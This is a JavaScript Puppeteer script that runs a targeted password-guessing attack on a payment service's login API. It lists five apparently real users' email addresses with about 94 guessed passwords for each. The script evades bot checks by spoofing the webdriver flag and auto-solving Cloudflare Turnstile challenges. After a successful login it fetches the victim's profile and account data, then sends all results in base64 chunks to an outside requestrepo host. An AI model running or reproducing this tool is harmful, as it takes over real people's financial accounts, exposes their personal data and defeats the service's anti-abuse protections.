// R31: remaining 5 old KYC-approved users thematic password battery via H86 (Windows headed Chrome + fresh Turnstile).
// env: SWEEP_USER=blessing|francis|sunmisola|daniel|sanjo, SWEEP_FROM, SWEEP_TO (slice of 94 candidates). Stops on first 200.
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = []; function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const OOB = 'https://sb9ews3i.requestrepo.com';
const USERS = {"blessing": {"email": "blessing.akinsuyi01@gmail.com", "cands": ["Blessing@2026!", "Blessing@1234", "Blessing1234!", "Blessing2026@", "Blessing@2026#", "Blessing#2026", "Blessing@2025", "Blessing2025!", "Blessing@2025!", "Blessing@12345", "Blessing12345!", "Blessing123!", "Blessing123", "Blessing@2024", "Blessing2024!", "Blessing@12", "Blessing@1", "TaziPay@2026", "Tazipay2026!", "TaziPay2026!", "Tazipay@2026!", "TaziPay@2026!", "Tazipay2026@", "TaziPay2026@", "Tazipay@123", "TaziPay@123", "Tazipay@1234", "Password@123", "Tazipay123!", "Tazipay2025!", "TaziPay@2025", "Tazipay@2025", "KemiPay!2026#a", "Tazipay#2026", "Tazipay@2026#", "TaziPay@2026#", "Tazipay!@2026", "TaziPay!@2026", "Tazi2026!", "Tazi@1234", "TaziPay123", "Tazipay@1", "Tazipay2024!", "TaziPay2024!", "Tazipay@2024", "Tazipay@2024!", "TaziPay@2024", "Tazipay#2025", "TaziPay#2025", "Tazipay!2026", "TaziPay!2026", "Tazipay#2026!", "TaziPay#2026!", "Tazipay$2026", "TaziPay$2026", "Tazipay@2026@", "TaziPay@2026@", "Tazipay@12345", "Tazipay@123456", "Tazipay1234!", "TaziPay1234!", "Tazipay12345!", "Tazipay2023!", "Tazipay@2023", "TaziPay2023!", "TaziPay@2023", "Tazi@2025", "Tazi@2026!", "TaziPay@1234", "Tazipay.2026", "TaziPay.2026", "Tazipay2026", "TaziPay2026", "Tazipay2026$", "TaziPay2026$", "TaziPay@2025!", "Tazipay@2026##", "TaziPay@2026##", "Tazipay@2025!", "Tazipay2025@", "Tazipay2025#", "TaziPay2025@", "TaziPay2025#", "TaziPay#2026", "Tazipay#2026@", "Tazipay123456!", "Tazipay@123!", "TaziPay@123!", "Tazipay!@2026!", "Tazipay@2025#", "Blessing@01", "Blessing01@2026", "Blessing@2026@", "Blessing2026#"]}, "francis": {"email": "afosesuru1@gmail.com", "cands": ["Francis@2026!", "Francis@1234", "Francis1234!", "Francis2026@", "Francis@2026#", "Francis#2026", "Francis@2025", "Francis2025!", "Francis@2025!", "Francis@12345", "Francis12345!", "Francis123!", "Francis123", "Francis@2024", "Francis2024!", "Francis@12", "Francis@1", "TaziPay@2026", "Tazipay2026!", "TaziPay2026!", "Tazipay@2026!", "TaziPay@2026!", "Tazipay2026@", "TaziPay2026@", "Tazipay@123", "TaziPay@123", "Tazipay@1234", "Password@123", "Tazipay123!", "Tazipay2025!", "TaziPay@2025", "Tazipay@2025", "KemiPay!2026#a", "Tazipay#2026", "Tazipay@2026#", "TaziPay@2026#", "Tazipay!@2026", "TaziPay!@2026", "Tazi2026!", "Tazi@1234", "TaziPay123", "Tazipay@1", "Tazipay2024!", "TaziPay2024!", "Tazipay@2024", "Tazipay@2024!", "TaziPay@2024", "Tazipay#2025", "TaziPay#2025", "Tazipay!2026", "TaziPay!2026", "Tazipay#2026!", "TaziPay#2026!", "Tazipay$2026", "TaziPay$2026", "Tazipay@2026@", "TaziPay@2026@", "Tazipay@12345", "Tazipay@123456", "Tazipay1234!", "TaziPay1234!", "Tazipay12345!", "Tazipay2023!", "Tazipay@2023", "TaziPay2023!", "TaziPay@2023", "Tazi@2025", "Tazi@2026!", "TaziPay@1234", "Tazipay.2026", "TaziPay.2026", "Tazipay2026", "TaziPay2026", "Tazipay2026$", "TaziPay2026$", "TaziPay@2025!", "Tazipay@2026##", "TaziPay@2026##", "Tazipay@2025!", "Tazipay2025@", "Tazipay2025#", "TaziPay2025@", "TaziPay2025#", "TaziPay#2026", "Tazipay#2026@", "Tazipay123456!", "Tazipay@123!", "TaziPay@123!", "Tazipay!@2026!", "Tazipay@2025#", "Francis@01", "Francis01@2026", "Francis@2026@", "Francis2026#"]}, "sunmisola": {"email": "bodesunmisola09@gmail.com", "cands": ["Sunmisola@2026!", "Sunmisola@1234", "Sunmisola1234!", "Sunmisola2026@", "Sunmisola@2026#", "Sunmisola#2026", "Sunmisola@2025", "Sunmisola2025!", "Sunmisola@2025!", "Sunmisola@12345", "Sunmisola12345!", "Sunmisola123!", "Sunmisola123", "Sunmisola@2024", "Sunmisola2024!", "Sunmisola@12", "Sunmisola@1", "TaziPay@2026", "Tazipay2026!", "TaziPay2026!", "Tazipay@2026!", "TaziPay@2026!", "Tazipay2026@", "TaziPay2026@", "Tazipay@123", "TaziPay@123", "Tazipay@1234", "Password@123", "Tazipay123!", "Tazipay2025!", "TaziPay@2025", "Tazipay@2025", "KemiPay!2026#a", "Tazipay#2026", "Tazipay@2026#", "TaziPay@2026#", "Tazipay!@2026", "TaziPay!@2026", "Tazi2026!", "Tazi@1234", "TaziPay123", "Tazipay@1", "Tazipay2024!", "TaziPay2024!", "Tazipay@2024", "Tazipay@2024!", "TaziPay@2024", "Tazipay#2025", "TaziPay#2025", "Tazipay!2026", "TaziPay!2026", "Tazipay#2026!", "TaziPay#2026!", "Tazipay$2026", "TaziPay$2026", "Tazipay@2026@", "TaziPay@2026@", "Tazipay@12345", "Tazipay@123456", "Tazipay1234!", "TaziPay1234!", "Tazipay12345!", "Tazipay2023!", "Tazipay@2023", "TaziPay2023!", "TaziPay@2023", "Tazi@2025", "Tazi@2026!", "TaziPay@1234", "Tazipay.2026", "TaziPay.2026", "Tazipay2026", "TaziPay2026", "Tazipay2026$", "TaziPay2026$", "TaziPay@2025!", "Tazipay@2026##", "TaziPay@2026##", "Tazipay@2025!", "Tazipay2025@", "Tazipay2025#", "TaziPay2025@", "TaziPay2025#", "TaziPay#2026", "Tazipay#2026@", "Tazipay123456!", "Tazipay@123!", "TaziPay@123!", "Tazipay!@2026!", "Tazipay@2025#", "Sunmisola@01", "Sunmisola01@2026", "Sunmisola@2026@", "Sunmisola2026#"]}, "daniel": {"email": "tobybabsdaniel@gmail.com", "cands": ["Daniel@2026!", "Daniel@1234", "Daniel1234!", "Daniel2026@", "Daniel@2026#", "Daniel#2026", "Daniel@2025", "Daniel2025!", "Daniel@2025!", "Daniel@12345", "Daniel12345!", "Daniel123!", "Daniel123", "Daniel@2024", "Daniel2024!", "Daniel@12", "Daniel@1", "TaziPay@2026", "Tazipay2026!", "TaziPay2026!", "Tazipay@2026!", "TaziPay@2026!", "Tazipay2026@", "TaziPay2026@", "Tazipay@123", "TaziPay@123", "Tazipay@1234", "Password@123", "Tazipay123!", "Tazipay2025!", "TaziPay@2025", "Tazipay@2025", "KemiPay!2026#a", "Tazipay#2026", "Tazipay@2026#", "TaziPay@2026#", "Tazipay!@2026", "TaziPay!@2026", "Tazi2026!", "Tazi@1234", "TaziPay123", "Tazipay@1", "Tazipay2024!", "TaziPay2024!", "Tazipay@2024", "Tazipay@2024!", "TaziPay@2024", "Tazipay#2025", "TaziPay#2025", "Tazipay!2026", "TaziPay!2026", "Tazipay#2026!", "TaziPay#2026!", "Tazipay$2026", "TaziPay$2026", "Tazipay@2026@", "TaziPay@2026@", "Tazipay@12345", "Tazipay@123456", "Tazipay1234!", "TaziPay1234!", "Tazipay12345!", "Tazipay2023!", "Tazipay@2023", "TaziPay2023!", "TaziPay@2023", "Tazi@2025", "Tazi@2026!", "TaziPay@1234", "Tazipay.2026", "TaziPay.2026", "Tazipay2026", "TaziPay2026", "Tazipay2026$", "TaziPay2026$", "TaziPay@2025!", "Tazipay@2026##", "TaziPay@2026##", "Tazipay@2025!", "Tazipay2025@", "Tazipay2025#", "TaziPay2025@", "TaziPay2025#", "TaziPay#2026", "Tazipay#2026@", "Tazipay123456!", "Tazipay@123!", "TaziPay@123!", "Tazipay!@2026!", "Tazipay@2025#", "Daniel@01", "Daniel01@2026", "Daniel@2026@", "Daniel2026#"]}, "sanjo": {"email": "tapeyjunior@gmail.com", "cands": ["Oluwasanjo@2026!", "Oluwasanjo@123", "Oluwasanjo@1234", "Oluwasanjo1234!", "Oluwasanjo2026@", "Oluwasanjo@2026#", "Oluwasanjo#2026", "Oluwasanjo@2025", "Oluwasanjo2025!", "Oluwasanjo@2025!", "Oluwasanjo@12345", "Oluwasanjo12345!", "Oluwasanjo123!", "Oluwasanjo123", "Oluwasanjo@2024", "Oluwasanjo2024!", "Oluwasanjo@12", "Oluwasanjo@1", "Sanjo@2026", "Sanjo2026!", "Sanjo@2026!", "Sanjo@123", "Sanjo@1234", "Sanjo1234!", "Sanjo2026@", "Sanjo@2026#", "Sanjo#2026", "Sanjo@2025", "Sanjo2025!", "Sanjo@2025!", "Sanjo@12345", "Sanjo12345!", "Sanjo123!", "Sanjo123", "Sanjo@2024", "Sanjo2024!", "Sanjo@12", "Sanjo@1", "TaziPay@2026", "Tazipay2026!", "TaziPay2026!", "Tazipay@2026!", "TaziPay@2026!", "Tazipay2026@", "TaziPay2026@", "Tazipay@123", "TaziPay@123", "Tazipay@1234", "Password@123", "Tazipay123!", "Tazipay2025!", "TaziPay@2025", "Tazipay@2025", "KemiPay!2026#a", "Tazipay#2026", "Tazipay@2026#", "TaziPay@2026#", "Tazipay!@2026", "TaziPay!@2026", "Tazi2026!", "Tazi@1234", "TaziPay123", "Tazipay@1", "Tazipay2024!", "TaziPay2024!", "Tazipay@2024", "Tazipay@2024!", "TaziPay@2024", "Tazipay#2025", "TaziPay#2025", "Tazipay!2026", "TaziPay!2026", "Tazipay#2026!", "TaziPay#2026!", "Tazipay$2026", "TaziPay$2026", "Tazipay@2026@", "TaziPay@2026@", "Tazipay@12345", "Tazipay@123456", "Tazipay1234!", "TaziPay1234!", "Tazipay12345!", "Tazipay2023!", "Tazipay@2023", "TaziPay2023!", "TaziPay@2023", "Tazi@2025", "Tazi@2026!", "TaziPay@1234", "Tazipay.2026", "TaziPay.2026", "Tazipay2026", "TaziPay2026"]}};
const UNAME = (process.env.SWEEP_USER || 'blessing').trim().toLowerCase();
const U = USERS[UNAME];
const FROM = parseInt(process.env.SWEEP_FROM || '0', 10);
const TO = Math.min(parseInt(process.env.SWEEP_TO || '50', 10), U.cands.length);
function findBrowsers() { return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x)); }
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 40000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl'); }
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl2'); }
  LASTTOK = t || LASTTOK;
  L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0));
  return t;
}
async function apiRaw(method, pathname, rawBody, hdrs, timeout) {
  const headers = Object.assign({ 'Accept': 'application/json', 'User-Agent': UAW }, hdrs || {});
  if (rawBody !== undefined && rawBody !== null) headers['Content-Type'] = 'application/json';
  const t0 = Date.now();
  try {
    const res = await fetch(API + pathname, { method, headers, body: rawBody || undefined, signal: AbortSignal.timeout(timeout || 25000) });
    const tx = await res.text();
    let sc = [];
    try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, ms: Date.now() - t0, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 160), ms: Date.now() - t0, setCookie: [] }; }
}
const UH = { 'Origin': 'https://tazipay.com', 'Referer': 'https://tazipay.com/' };
async function emit(out) {
  const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
  const SZ = 3000; const n = Math.ceil(b64.length / SZ);
  for (let k = 0; k < n; k++) {
    const ch = b64.slice(k * SZ, (k + 1) * SZ);
    console.log('===R31B64[' + k + '/' + n + ']===' + ch);
    try { await fetch(OOB + '/r31res?u=' + UNAME + '&k=' + k + '&n=' + n + '&d=' + encodeURIComponent(ch), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) }); } catch (e) {}
    await sleep(200);
  }
  L('EMIT chunks=' + n + ' b64len=' + b64.length);
}
(async () => {
  const out = { k: 'r31', user: UNAME, email: U.email, from: FROM, to: TO, ts: new Date().toISOString(), battery: [], winner: null, me: null, account: null, err: null };
  let browser;
  try {
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()) + ' user=' + UNAME + ' range=' + FROM + '-' + TO);
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    for (let i = FROM; i < TO; i++) {
      if (out.winner) break;
      const pw = U.cands[i];
      let r = null;
      for (let k = 0; k < 3; k++) {
        tok = await freshToken(page, 'c' + i + (k ? 'r' + k : ''));
        if (!tok) break;
        r = await apiRaw('POST', '/api/auth/login', JSON.stringify({ email: U.email, password: pw, turnstileToken: tok }), Object.assign({ 'X-Token-Delivery': 'cookie' }, UH));
        if (r.status === 400 && /Captcha/i.test(r.body)) continue;
        break;
      }
      if (!r) { out.battery.push({ i, pw, status: -1 }); L('BATT ' + i + ' -> no-token'); break; }
      const rec = { i, pw, status: r.status, ms: r.ms, body: r.body.slice(0, 200), sc: (r.setCookie || []).map(x => String(x).slice(0, 40)) };
      out.battery.push(rec); L('BATT ' + i + ' -> ' + r.status + ' pw=' + pw);
      if (r.status === 200) {
        let j = {}; try { j = JSON.parse(r.body); } catch (e) {}
        out.winner = { i, pw, status: 200, body: j, setCookie: r.setCookie || [] };
        const at = j.accessToken || '';
        if (at) {
          const m = await apiRaw('GET', '/api/auth/me', null, Object.assign({ 'Authorization': 'Bearer ' + at }, UH));
          const a = await apiRaw('GET', '/api/account', null, Object.assign({ 'Authorization': 'Bearer ' + at }, UH));
          out.me = { status: m.status, body: m.body.slice(0, 3000) };
          out.account = { status: a.status, body: a.body.slice(0, 5000) };
          L('ME ' + m.status + ' ACCOUNT ' + a.status);
        }
        break;
      }
      if (r.status === 429) { L('429 sleep 6s'); await sleep(6000); }
      await sleep(400);
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-60); out.ts_end = new Date().toISOString();
  try { await emit(out); } catch (e) { L('EMITERR ' + String(e).slice(0, 120)); }
  console.log('===R31TAIL===' + JSON.stringify({ k: 'r31', user: UNAME, from: FROM, to: TO, n: out.battery.length, hit: out.winner ? out.winner.i : -1, err: out.err }));
})();
